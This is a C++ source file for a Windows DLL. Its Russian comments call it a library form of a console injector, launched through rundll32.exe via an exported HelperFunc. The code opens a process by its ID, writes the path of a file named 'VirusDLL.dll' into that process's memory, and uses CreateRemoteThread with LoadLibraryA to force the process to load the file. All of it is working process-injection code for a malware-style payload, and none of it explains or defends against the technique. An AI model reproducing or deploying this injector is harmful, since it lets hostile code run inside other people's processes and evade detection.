
#include <Windows.h>
#include <winerror.h>

// такой же инжектор, только не в виде отдельной программы а в виде либы. Есть одна экспортируемая функция HelperFunc,
// которую умеет вызывать стандартная утилита rundll32.exe
// внутрии HelperFunc вызываем dll инжектор который делает тоже самое, что и консольный
void DllInjector(DWORD dwProcessID)
{
    wchar_t wszBuff[100];
    char szDLLPathToInject[] = { "VirusDLL.dll" };
    int nDLLPathLen = lstrlenA(szDLLPathToInject);
    int nTotBytesToAllocate = nDLLPathLen + 1; 
    
    HANDLE hProcess = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_WRITE | PROCESS_VM_OPERATION, FALSE, dwProcessID);

    
    LPVOID lpHeapBaseAddress1 = VirtualAllocEx(hProcess, NULL, nTotBytesToAllocate, MEM_COMMIT, PAGE_READWRITE);

    SIZE_T lNumberOfBytesWritten = 0;
    WriteProcessMemory(hProcess, lpHeapBaseAddress1, szDLLPathToInject, nTotBytesToAllocate, &lNumberOfBytesWritten);

    LPTHREAD_START_ROUTINE lpLoadLibraryStartAddress = (LPTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandleW(L"Kernel32.dll"), "LoadLibraryA");

    CreateRemoteThread(hProcess, NULL, 0, lpLoadLibraryStartAddress, lpHeapBaseAddress1, 0, NULL);

    CloseHandle(hProcess);
}

extern "C"
{
    __declspec(dllexport) void WINAPI HelperFunc(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow)
    {
        DllInjector(atoi(lpszCmdLine));
    }
}

BOOL WINAPI DllMain(
    HINSTANCE hinstDLL,  
    DWORD fdwReason,     
    LPVOID lpvReserved) 
{
    switch (fdwReason)
    {
    case DLL_PROCESS_ATTACH:
        break;

    case DLL_THREAD_ATTACH:
        break;

    case DLL_THREAD_DETACH:
        break;

    case DLL_PROCESS_DETACH:

        if (lpvReserved != nullptr)
        {
            break; 
        }

        break;
    }
    return TRUE;  
}